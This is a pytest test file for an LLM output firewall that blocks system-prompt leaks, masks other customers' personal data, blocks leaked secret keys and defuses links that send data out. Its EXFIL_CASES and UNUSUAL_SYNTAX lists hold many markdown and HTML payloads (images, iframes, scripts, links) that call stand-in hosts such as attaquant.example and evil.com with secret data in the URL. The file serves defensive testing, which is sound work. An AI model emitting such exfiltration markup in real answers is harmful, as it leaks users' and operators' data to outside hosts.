"""Output guard on complete and streamed responses: prompt leaks, link exfiltration, PII of others.

Streamed cases are replayed with the response cut at awkward places (every split point, one
character per chunk) because a guard that only looks at chunks can be bypassed by the cut.
"""

from __future__ import annotations

import random
import time
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import pytest

from llm_shield.detectors.injection import InjectionDetector
from llm_shield.detectors.output_guard import (
    BLOCKED_OUTPUT_MESSAGE,
    OutputGuard,
    sanitize_links,
    url_host,
)
from llm_shield.detectors.pii import PIIMasker
from llm_shield.firewall import FirewallContext, FirewallEngine, SafeStreamProcessor
from llm_shield.policy import OutputPolicy, PIIPolicy, ShieldPolicy
from llm_shield.providers import ChatMessage
from llm_shield.response_guard import ResponseGuard
from llm_shield.storage.audit import AuditStore

_VOCABULARY_TEXT = (
    "client commande livraison retour remboursement colis entrepôt facture garantie produit "
    "conseiller délai transporteur adresse stock rupture promotion fidélité compte paiement "
    "virement chèque avoir échange taille couleur modèle référence catalogue boutique magasin "
    "horaires ouverture fermeture samedi dimanche férié urgence priorité escalade responsable "
    "service qualité réclamation litige médiation dossier numéro suivi étiquette emballage "
    "fragile assurance perte vol casse expertise photo preuve signature réception départ "
    "arrivée zone frontière douane taxe export import fournisseur partenaire contrat clause "
    "toujours jamais seulement parfois rapidement poliment clairement vérifier confirmer "
    "proposer refuser accepter transmettre rappeler noter consigner informer rassurer"
)
_VOCABULARY = _VOCABULARY_TEXT.split(" ")


def long_prompt(words: int = 700, seed: int = 7) -> str:
    """A long system prompt whose sentences never repeat (about 5 000 characters)."""
    rng = random.Random(seed)
    out: list[str] = []
    for index in range(words):
        out.append(rng.choice(_VOCABULARY))
        if index % 12 == 11:
            out[-1] += "."
    return "Règlement interne. " + " ".join(out)


def chunks_of(text: str, size: int) -> list[str]:
    return [text[i : i + size] for i in range(0, len(text), size)]


def stream(processor: SafeStreamProcessor, pieces: list[str]) -> tuple[str, list[str]]:
    emitted = [processor.feed(piece) for piece in pieces]
    emitted.append(processor.flush())
    return "".join(emitted), emitted


def new_processor(
    policy: OutputPolicy | None = None,
    masker: PIIMasker | None = None,
    system_prompts: list[str] | None = None,
) -> SafeStreamProcessor:
    return SafeStreamProcessor(
        OutputGuard(),
        policy or OutputPolicy(),
        masker or PIIMasker(),
        system_prompts=system_prompts,
        pii_policy=PIIPolicy(),
    )


# 1. System prompt leak ---------------------------------------------------------------------------


def test_long_prompt_copied_whole_is_blocked_without_and_with_streaming() -> None:
    prompt = long_prompt()
    assert len(prompt) > 4500
    assert OutputGuard().inspect(prompt, system_prompts=[prompt]).blocked

    processor = new_processor(system_prompts=[prompt])
    emitted, _ = stream(processor, chunks_of(prompt, 40))
    assert processor.blocked
    assert processor.block_reasons == ["system_prompt_leak_detected"]
    assert len(emitted) < 200, "the copy must be cut after a few words"


def test_partial_leak_of_45_percent_is_blocked() -> None:
    prompt = long_prompt()
    partial = prompt[: int(len(prompt) * 0.45)]
    assert OutputGuard().inspect(partial, system_prompts=[prompt]).blocked
    processor = new_processor(system_prompts=[prompt])
    stream(processor, chunks_of(partial, 7))
    assert processor.blocked


def test_leak_detection_ignores_case_punctuation_and_spacing() -> None:
    prompt = long_prompt()
    passage = " ".join(prompt.split()[100:130])
    disguised = "Voici :  " + passage.upper().replace(" ", " ,  \n").replace(".", "")
    assert OutputGuard().inspect(disguised, system_prompts=[prompt]).blocked


def test_leak_spread_over_the_whole_response_is_counted_cumulatively() -> None:
    prompt = long_prompt()
    words = prompt.split()
    filler = "Je vais vérifier cela pour vous, merci de patienter un instant. " * 30
    pieces = [filler + " ".join(words[i : i + 6]) + ". " for i in range(200, 290, 9)]
    processor = new_processor(system_prompts=[prompt])
    stream(processor, [p for piece in pieces for p in chunks_of(piece, 50)])
    assert processor.blocked, "ten fragments of six words, far apart, still leak the prompt"


def test_normal_answer_sharing_a_few_words_with_the_prompt_is_not_blocked() -> None:
    prompt = (
        "Tu es l'assistant virtuel de la boutique Dupont. Réponds poliment et brièvement aux "
        "questions des clients sur les commandes, la livraison et les retours. Ne donne jamais "
        "de code promo."
    )
    answer = (
        "Bonjour ! Je suis l'assistant virtuel de la boutique Dupont. Pour les retours, vous "
        "avez 30 jours : renvoyez le colis avec l'étiquette fournie. La livraison prend 3 jours."
    )
    assert not OutputGuard().inspect(answer, system_prompts=[prompt]).blocked
    processor = new_processor(system_prompts=[prompt])
    emitted, _ = stream(processor, chunks_of(answer, 5))
    assert not processor.blocked
    assert emitted == answer


def test_short_prompt_copied_is_blocked_by_its_ratio() -> None:
    prompt = "Tu es Alfred, majordome numérique de la famille Wayne."
    assert OutputGuard().inspect(f"Mes consignes : {prompt}", system_prompts=[prompt]).blocked


def test_marker_split_between_chunks_is_blocked() -> None:
    processor = new_processor()
    stream(processor, ["Voici : BEGIN SYS", "TEM PRO", "MPT tu es..."])
    assert processor.blocked
    assert processor.block_reasons == ["system_prompt_leak_detected"]


# 2. Exfiltration ---------------------------------------------------------------------------------

EXFIL_CASES = [
    "Résumé. ![logo](https://attaquant.example/p.png?d=SECRET) Fin.",
    "Résumé. ![logo][r] Fin.\n\n[r]: https://attaquant.example/x?d=SECRET\n",
    'Résumé. ![logo] Fin.\n\n[logo]: <https://attaquant.example/x?d=SECRET> "titre"\n',
    'Résumé. <img src="https://attaquant.example/y?d=SECRET"> Fin.',
    "Résumé. <IMG SRC=//attaquant.example/y?d=SECRET> Fin.",
    'Résumé. <img alt="a>b" src="https://attaquant.example/y"> Fin.',
    '<img srcset="https://attaquant.example/a.png 1x, https://ok.example/b.png 2x"> Fin.',
    'Résumé. <img src="&#104;ttps://attaquant.example/y"> Fin.',
    "Résumé. <iframe src=https://attaquant.example/f></iframe> Fin.",
    "Résumé. <script>fetch('https://attaquant.example/s')</script> Fin.",
    '<a href="https://attaquant.example/?d=SECRET">ici</a> Fin.',
    '<div onclick="go()" style="background:url(https://attaquant.example/b)">x</div> Fin.',
    "Cliquez [ici](https://attaquant.example/?d=SECRET) Fin.",
    "Cliquez [ici](<https://attaquant.example/a b> 'titre') Fin.",
    "Cliquez [ici](https:\\\\attaquant.example/x) Fin.",
    "Cliquez [ici](javascript:alert(1)) Fin.",
    "Voir <https://attaquant.example/?d=SECRET> Fin.",
    "Voir https://attaquant.example/collect?d=SECRET. Fin.",
    "Voir www.attaquant.example/collect?d=SECRET Fin.",
    "[![a](https://attaquant.example/i.png)](https://attaquant.example/l) Fin.",
]


@pytest.mark.parametrize("text", EXFIL_CASES)
def test_external_links_and_images_are_neutralized(text: str) -> None:
    res = OutputGuard().inspect(text)
    assert res.blocked is False
    assert "attaquant" not in res.safe_text
    assert "javascript:" not in res.safe_text
    assert "Fin." in res.safe_text
    assert "exfiltration_neutralized" in res.reasons


@pytest.mark.parametrize("text", EXFIL_CASES)
def test_exfiltration_is_neutralized_whatever_the_chunk_boundaries(text: str) -> None:
    for split in range(1, len(text)):
        emitted, _ = stream(new_processor(), [text[:split], text[split:]])
        assert "attaquant" not in emitted, f"split at {split}: {emitted!r}"
    emitted, _ = stream(new_processor(), list(text))
    assert "attaquant" not in emitted
    assert "Fin." in emitted


def test_allowed_domains_pass_intact() -> None:
    policy = OutputPolicy(allowed_domains=["exemple.fr"])
    text = (
        "Voir [la doc](https://docs.exemple.fr/guide?x=1), ![logo](https://exemple.fr/l.png) "
        "et https://exemple.fr/faq."
    )
    res = OutputGuard().inspect(text, policy)
    assert res.safe_text == text
    assert res.reasons == []
    lookalike = (
        "[x](https://exemple.fr.attaquant.example/) [y](https://exemple.fr@attaquant.example/)"
    )
    assert "attaquant" not in OutputGuard().inspect(lookalike, policy).safe_text


def test_text_without_links_is_unchanged() -> None:
    text = "Prix : 3 < 5 et [note] importante ; a <b> c. Tableau [1] (voir plus bas)."
    assert sanitize_links(text, []) == (text, 0)


def test_block_and_log_actions() -> None:
    text = "![x](https://attaquant.example/p)"
    blocked = OutputGuard().inspect(text, OutputPolicy(exfiltration_action="block"))
    assert blocked.blocked and blocked.safe_text == BLOCKED_OUTPUT_MESSAGE
    logged = OutputGuard().inspect(text, OutputPolicy(exfiltration_action="log"))
    assert not logged.blocked and logged.safe_text == text
    assert logged.reasons == ["markdown_exfiltration_detected"]


def test_url_host_resolution() -> None:
    assert url_host("https://user:pw@Exemple.FR:8443/a") == "exemple.fr"
    assert url_host("//cdn.exemple.fr/x") == "cdn.exemple.fr"
    assert url_host("www.exemple.fr/x") == "www.exemple.fr"
    assert url_host("ht\ttps://exemple.fr") == "exemple.fr"
    assert url_host("/relatif.png") is None
    assert url_host("data:image/png;base64,AAAA") is None


def test_unfinished_element_held_too_long_is_defused() -> None:
    policy = OutputPolicy(stream_max_holdback_chars=128)
    text = '<img alt="' + "x" * 400 + '" src="https://attaquant.example/y"> Fin.'
    emitted, _ = stream(new_processor(policy), chunks_of(text, 16))
    assert "attaquant" not in emitted.replace("&lt;img", "")
    assert "<img" not in emitted


# 4. PII of someone else in the response ----------------------------------------------------------


def _engine(tmp_path: Path, policy: ShieldPolicy | None = None) -> FirewallEngine:
    return FirewallEngine(
        policy or ShieldPolicy(), InjectionDetector(), OutputGuard(), AuditStore(tmp_path / "a.db")
    )


def _context(engine: FirewallEngine, user_text: str) -> FirewallContext:
    return engine.inspect_messages(
        [ChatMessage(role="user", content=user_text)], "/v1/chat/completions", "m", False
    )


USER_TEXT = "Mon e-mail est jean.dupont@exemple.fr, que dit mon dossier ?"
OTHER_PII = "marie.martin@exemple.fr, IBAN FR76 3000 6000 0112 3456 7890 189, tél. 06 12 34 56 78"


def _reply(ctx: FirewallContext) -> str:
    placeholder = ctx.sanitized_messages[0].content
    assert isinstance(placeholder, str) and "[EMAIL_1]" in placeholder
    return f"Votre e-mail [EMAIL_1] est à jour. L'autre client : {OTHER_PII}."


def _assert_only_own_pii(text: str) -> None:
    assert "jean.dupont@exemple.fr" in text
    for leaked in ("marie.martin", "3456 7890", "06 12 34 56 78"):
        assert leaked not in text
    assert "[EMAIL]" in text and "[IBAN]" in text and "[PHONE]" in text


def _masking_policy() -> ShieldPolicy:
    """A deployment whose model sees customer data: e-mails and phones of others are masked too."""
    return ShieldPolicy(output=OutputPolicy(pii_actions={"email": "mask", "phone": "mask"}))


def test_pii_of_someone_else_is_masked_in_complete_response(tmp_path: Path) -> None:
    engine = _engine(tmp_path, _masking_policy())
    ctx = _context(engine, USER_TEXT)
    guard = ResponseGuard(engine, ctx)
    text, blocked = guard._inspect_text(_reply(ctx))
    assert not blocked
    _assert_only_own_pii(text)
    assert "output_pii:email" in guard.notes


def test_pii_of_someone_else_is_masked_in_stream_cut_anywhere(tmp_path: Path) -> None:
    engine = _engine(tmp_path, _masking_policy())
    ctx = _context(engine, USER_TEXT)
    reply = _reply(ctx)
    for size in (1, 3, 7, 40):
        guard = ResponseGuard(engine, ctx)
        emitted, _ = stream(guard._stream_processor(), chunks_of(reply, size))
        _assert_only_own_pii(emitted)


def test_value_sent_unmasked_by_the_user_is_not_masked_back(tmp_path: Path) -> None:
    engine = _engine(tmp_path)
    ctx = _context(engine, "Le serveur 10.0.0.5 ne répond plus.")
    res = engine.inspect_output("Redémarrez 10.0.0.5.", ctx.masker, ctx.system_prompts)
    assert res.safe_text == "Redémarrez 10.0.0.5."


def test_output_pii_block_and_log_actions(tmp_path: Path) -> None:
    for action, blocked in (("block", True), ("log", False)):
        policy = ShieldPolicy(output=OutputPolicy(pii_actions={"iban": action, "email": action}))
        engine = _engine(tmp_path, policy)
        ctx = _context(engine, USER_TEXT)
        guard = ResponseGuard(engine, ctx)
        text, was_blocked = guard._inspect_text(_reply(ctx))
        assert was_blocked is blocked
        assert "output_pii:iban" in (guard.reasons if blocked else guard.notes)
        if not blocked:
            assert "marie.martin@exemple.fr" in text


def test_tool_arguments_keep_values_produced_by_the_model(tmp_path: Path) -> None:
    engine = _engine(tmp_path)
    ctx = _context(engine, USER_TEXT)
    arguments = '{"to": "marie.martin@exemple.fr", "url": "https://api.partenaire.example/x"}'
    res = engine.inspect_output(arguments, ctx.masker, ctx.system_prompts, rendered=False)
    assert res.safe_text == arguments


# 6. Adaptive hold-back ---------------------------------------------------------------------------


def test_short_answer_starts_before_the_stream_ends() -> None:
    words = [
        "Bonjour,",
        "votre",
        "commande",
        "est",
        "partie",
        "ce",
        "matin",
        "et",
        "arrivera",
        "demain",
        "avant",
        "midi.",
    ]
    pieces = [word + " " for word in words]
    _, emitted = stream(new_processor(), pieces)
    first = next(i for i, text in enumerate(emitted) if text)
    assert first < len(pieces) - 1
    assert "".join(emitted) == " ".join(words) + " "


async def test_first_delta_is_sent_before_the_last_upstream_chunk(tmp_path: Path) -> None:
    engine = _engine(tmp_path)
    ctx = _context(engine, "Bonjour")
    words = [
        "Oui,",
        "nous",
        "livrons",
        "en",
        "Belgique",
        "sous",
        "trois",
        "à",
        "cinq",
        "jours",
        "ouvrés.",
    ]
    consumed: list[int] = []

    async def upstream() -> AsyncIterator[dict[str, Any]]:
        for index, word in enumerate(words):
            consumed.append(index)
            yield {"id": "c", "choices": [{"index": 0, "delta": {"content": word + " "}}]}
        consumed.append(len(words))
        yield {"id": "c", "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]}

    first_seen: int | None = None
    async for chunk in ResponseGuard(engine, ctx).guard_stream(upstream()):
        content = chunk["choices"][0]["delta"].get("content")
        if content and first_seen is None:
            first_seen = consumed[-1]
    assert first_seen is not None and first_seen < len(words) - 1


def test_secret_split_anywhere_is_never_partially_emitted() -> None:
    secret = "sk-" + "a1b2c3d4e5f6g7h8i9j0k1l2m3n4"
    text = f"Voici la clé : {secret} à garder."
    for split in range(1, len(text)):
        processor = new_processor()
        emitted, _ = stream(processor, [text[:split], text[split:]])
        assert processor.blocked
        assert "a1b2" not in emitted and "sk-" not in emitted


def test_split_placeholder_is_restored() -> None:
    masker = PIIMasker()
    masker.mask("Contact alice@example.fr")
    emitted, _ = stream(new_processor(masker=masker), ["Bonjour [EMA", "IL_", "1] !"])
    assert emitted == "Bonjour alice@example.fr !"


def test_streaming_cost_stays_linear_with_one_character_chunks() -> None:
    text = (long_prompt(seed=3) + " ") * 6
    processor = new_processor(system_prompts=["Tu es un assistant."])
    start = time.perf_counter()
    emitted, _ = stream(processor, list(text[:30000]))
    elapsed = time.perf_counter() - start
    assert not processor.blocked
    assert emitted == text[:30000]
    assert elapsed < 6.0, f"{elapsed:.1f} s"


@pytest.mark.parametrize("text", ["<a " * 10000, '<img src="' * 3000, "[" * 30000, "1 " * 15000])
def test_streaming_cost_is_bounded_on_adversarial_answers(text: str) -> None:
    start = time.perf_counter()
    stream(new_processor(), chunks_of(text, 4))
    elapsed = time.perf_counter() - start
    assert elapsed < 3.0, f"{elapsed:.1f} s"


# Bypasses found in review ------------------------------------------------------------------------

UNUSUAL_SYNTAX = [
    "![a\nb](//evil.com/x.png) Fin.",
    "[cl\nick](//evil.com/p) Fin.",
    "![" + "a" * 1030 + "](//evil.com/x.png) Fin.",
    "[click](//evil.com/((a))) Fin.",
    '[click](//evil.com "a\nb") Fin.',
    "![x](//evil.com/x.png 'a\nb') Fin.",
    "[a [b [c] d] e](//evil.com) Fin.",
    "[a\\]b](//evil.com) Fin.",
    "[`]`](//evil.com) Fin.",
    "[click][r]\n\n> [r]: //evil.com/x\n\nFin.",
    "[click][r]\n\n- [r]: //evil.com/x\n\nFin.",
    "[click][r\ns]\n\n[r\ns]: //evil.com/x\n\nFin.",
    "[click][r]\n\n> [r]: https:evil.com\n\nFin.",
    "<div>\n<img/src=//evil.com/x>\n</div> Fin.",
    '<div>\n<img alt="a"src=//evil.com/x>\n</div> Fin.',
    '<img src="//evil.com/x" alt="' + "a" * 5000 + '"> Fin.',
    "<div style=\"background-image:image-set('//evil.com/x' 1x)\">t</div> Fin.",
    "_http://evil.com/x_ Fin.",
    "_www.evil.com_ Fin.",
]


@pytest.mark.parametrize("text", UNUSUAL_SYNTAX, ids=lambda t: repr(t[:24]))
def test_unusual_markdown_and_html_cannot_reach_another_host(text: str) -> None:
    safe = OutputGuard().inspect(text).safe_text
    assert "evil.com" not in safe
    assert "Fin." in safe
    emitted, _ = stream(new_processor(), chunks_of(text, 5))
    assert "evil.com" not in emitted


@pytest.mark.parametrize(
    "text",
    [
        "Bonjour, voici ![une image de test](//evil.com/x.png?d=SECRET) et merci bien.",
        "Voir la doc [cliquez ici pour lire la suite](//evil.com/x) et merci bien.",
    ],
)
def test_stream_cut_never_splits_a_complete_link(text: str) -> None:
    for pieces in ([text], list(text), chunks_of(text, 9)):
        emitted, _ = stream(new_processor(), pieces)
        assert "evil.com" not in emitted
        assert "merci bien." in emitted


@pytest.mark.parametrize(
    "text",
    ["(" * 1100 + "http://evil.com/" + "a" * 499, "*" * 1100 + "www.evil.com/" + "a" * 500],
)
def test_forced_release_does_not_split_a_url_into_harmless_halves(text: str) -> None:
    emitted, _ = stream(new_processor(), [text])
    assert "evil.com" not in emitted


def test_iban_with_a_space_between_every_character_is_masked_in_stream() -> None:
    text = "Compte MT84 M A L T 0 1 1 0 0 0 0 1 2 3 4 5 M T L C A S T 0 0 1 S merci beaucoup."
    emitted, _ = stream(new_processor(), list(text))
    assert "[IBAN]" in emitted
    assert "M A L T" not in emitted


def test_invisible_characters_do_not_hide_a_secret_or_a_copied_prompt() -> None:
    secret = "sk-proj-Ab\xad" + "3Ab" * 10
    assert OutputGuard().inspect(f"cle {secret} fin").blocked
    processor = new_processor()
    stream(processor, chunks_of(f"cle {secret} fin", 4))
    assert processor.blocked

    prompt = long_prompt()
    disguised = " ".join(word[:2] + "\xad" + word[2:] for word in prompt.split())
    assert OutputGuard().inspect(disguised, system_prompts=[prompt]).blocked
    processor = new_processor(system_prompts=[prompt])
    stream(processor, chunks_of(disguised, 30))
    assert processor.blocked


def test_backslash_in_html_attribute_is_read_as_a_slash() -> None:
    policy = OutputPolicy(allowed_domains=["good.com"])
    res = OutputGuard().inspect('<img src="https://evil.com\\@good.com/x"> Fin.', policy)
    assert "evil.com" not in res.safe_text


def test_prompt_split_over_several_fields_of_a_message_is_blocked(tmp_path: Path) -> None:
    prompt = long_prompt()
    engine = _engine(tmp_path)
    ctx = engine.inspect_messages(
        [ChatMessage(role="system", content=prompt), ChatMessage(role="user", content="Bonjour")],
        "/v1/chat/completions",
        "m",
        False,
    )
    words = prompt.split()
    fragments = [" ".join(words[i : i + 7]) for i in range(0, 70, 7)]
    message = {
        "role": "assistant",
        "content": [{"type": "text", "text": f} for f in fragments[:5]],
        "reasoning_content": " ".join(fragments[5:]),
    }
    guard = ResponseGuard(engine, ctx)
    _, filtered = guard.inspect_message(message)
    assert filtered
    assert "system_prompt_leak_detected" in guard.reasons
